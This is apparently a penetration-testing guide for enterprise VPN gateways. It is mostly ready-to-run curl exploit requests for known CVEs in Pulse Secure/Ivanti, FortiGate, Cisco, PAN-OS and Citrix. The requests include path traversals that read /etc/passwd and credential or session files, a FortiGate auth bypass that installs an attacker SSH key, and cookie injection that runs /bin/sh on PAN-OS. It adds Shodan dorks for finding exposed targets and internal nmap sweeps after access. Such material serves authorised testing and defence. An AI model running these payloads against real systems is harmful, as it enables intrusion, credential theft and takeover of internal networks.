# Enterprise VPN Security Testing

## Overview

Enterprise VPNs (Cisco AnyConnect, Palo Alto GlobalProtect, Pulse Secure/Ivanti, Fortinet FortiGate, Citrix Gateway) are critical perimeter targets. Vulnerabilities can expose the entire internal network to pre-auth RCE.

## Reconnaissance

### Fingerprint VPN Type
```bash
# HTTP banner grabbing
curl -sk https://<target>/ -D -

# Common paths per vendor
# Cisco AnyConnect
curl -sk https://<target>/+CSCOE+/logon.html
curl -sk https://<target>/webvpn.html

# Palo Alto GlobalProtect
curl -sk https://<target>/global-protect/login.esp
curl -sk https://<target>/ssl-vpn/hipreportcheck.esp

# Pulse Secure / Ivanti
curl -sk https://<target>/dana-na/auth/url_default/welcome.cgi

# Fortinet FortiGate
curl -sk https://<target>/remote/login

# Citrix Gateway
curl -sk https://<target>/vpn/index.html
```

### Version Detection
```bash
# Many VPNs expose version in HTTP headers or page source
curl -sk https://<target>/ | grep -iE "version|build|release"

# Shodan dorking
ssl:"GlobalProtect" port:443
ssl:"Cisco AnyConnect" port:443
http.title:"Pulse Connect Secure"
```

## Critical CVEs to Test

### Pulse Secure / Ivanti

**CVE-2019-11510 (Pre-Auth File Read)**
```bash
# Read /etc/passwd without authentication
curl -sk 'https://<target>/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/'

# Read session files (may contain credentials)
curl -sk 'https://<target>/dana-na/../dana/html5acc/guacamole/../../../../../../../data/runtime/mtmp/lmdb/dataa/data.mdb?/dana/html5acc/guacamole/'
```

**CVE-2021-22893 (Pre-Auth RCE)**
```bash
# SSRF to internal resource
POST /dana-na/auth/saml-sso.cgi
# Used in HAFNIUM attacks — patch verification
```

**CVE-2023-46805 + CVE-2024-21887 (Auth Bypass + RCE)**
```bash
# Auth bypass check
curl -sk 'https://<target>/api/v1/sessions/admin-users' \
  -H 'X-Forwarded-For: 127.0.0.1'

# If auth bypassed, command injection via API
POST /api/v1/license/keys-status/
{"cmd":"id"}
```

### Fortinet FortiGate

**CVE-2018-13379 (Pre-Auth File Read)**
```bash
# Read VPN credentials/session files
curl -sk 'https://<target>/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'

# Check response for session tokens or creds
```

**CVE-2022-40684 (Auth Bypass)**
```bash
# Auth bypass via HTTP method
curl -k -X PUT 'https://<target>/api/v2/cmdb/system/admin/admin' \
  -H 'User-Agent: Report Runner' \
  -H 'Content-Type: application/json' \
  -H 'Forwarded: for="[127.0.0.1]:8080";by="[127.0.0.1]:9000";' \
  -d '{"ssh-public-key1":"<attacker-pubkey>"}'
```

### Cisco AnyConnect

**CVE-2020-3259 / CVE-2020-3118 (ASA/FTD)**
```bash
# WebVPN unauthenticated memory disclosure
curl -sk 'https://<target>/+webvpn+/index.html' \
  -H 'Cookie: webvpnlogin=1; webvpnLang=en'

# Check ASA version
curl -sk 'https://<target>/+CSCOE+/session.html'
```

**CVE-2021-1445 (Clientless SSL VPN XSS)**
```bash
# Reflected XSS in WebVPN portal
GET /+CSCOE+/portal_inc.php?<XSS>
```

### Palo Alto GlobalProtect

**CVE-2019-1579 (Pre-Auth RCE)**
```bash
# Format string vulnerability
curl -sk 'https://<target>/global-protect/login.esp' \
  -d 'user=test&passwd=test&ok=Login&inputStr=%2500' -v
```

**CVE-2024-3400 (Pre-Auth Command Injection)**
```bash
# PAN-OS — CVSS 10.0
# Session cookie injection
curl -sk -c cookies.txt 'https://<target>/global-protect/login.esp' -d 'user=test&passwd=test'
# Inject into Cookie header
curl -sk 'https://<target>/global-protect/getconfig.esp' \
  -H "Cookie: SESSID=;/bin/sh -c 'id > /var/log/pan/sslvpn/test.log'"
```

### Citrix Gateway / ADC

**CVE-2019-19781 (Pre-Auth Directory Traversal → RCE)**
```bash
# Directory traversal (SHITRIX)
curl -sk 'https://<target>/vpn/../vpns/cfg/smb.conf'

# Chained RCE via NSC_ADFS
curl -sk 'https://<target>/vpns/portal/scripts/newbm.pl' \
  -d 'title=test&url=../../../netscaler/portal/templates/&desc=test&UI_inuse=RfWeb'
```

## Post-Authentication Testing

### Enumerate Accessible Internal Resources
Once authenticated to VPN:
```bash
# Internal DNS enumeration via split-tunnel
dig @<internal-dns> -t any internal.corp

# Host discovery on internal subnet
nmap -sn 10.0.0.0/8 --exclude <vpn-gateway>

# Common internal services to target
# AD/LDAP: 389, 636
# RDP: 3389
# SMB: 445
# vCenter: 443
# Jenkins: 8080
```

### Split Tunnel Escape
```bash
# Check if traffic is truly tunneled or split
# From VPN client, check routing table
route print          # Windows
netstat -rn          # Linux/Mac

# If split tunnel: direct internet traffic goes outside VPN
# May allow attacking internet resources while appearing as corporate IP
```

## Information Gathering from VPN Portal

```bash
# Many VPN portals expose internal app names and SSO targets
# Document every link on the authenticated portal:
# - Internal app names → target list
# - SSO endpoints → OAuth/SAML attack surface
# - File browser → check for sensitive shares
# - Internal web apps → test for vulns

# Citrix: exposed published apps list
# Pulse Secure: exposed bookmarks/links panel
```

## Reporting

| Vulnerability | Severity | Why |
|---------------|----------|-----|
| Pre-auth file read (CVE-2019-11510 etc) | P1 | Credential exposure without auth |
| Pre-auth RCE | P1 | Full VPN server compromise |
| Auth bypass | P1 | Access to all VPN-protected resources |
| Post-auth SSRF to internal | P2 | Internal network pivot |
| Credential in URL/GET | P3 | Logging exposure |
| XSS in VPN portal | P2–P3 | Session theft of VPN users |

Always note: VPN compromise = internal network access = potential for full domain compromise via AD.

## Tools

```bash
vulscan / nuclei -t cves/            # Template-based CVE scanning
shodan                               # Find VPN exposed instances
# Vendor-specific:
fortiscan                            # FortiGate scanner
pulse-scanner                        # Pulse Secure scanner
```
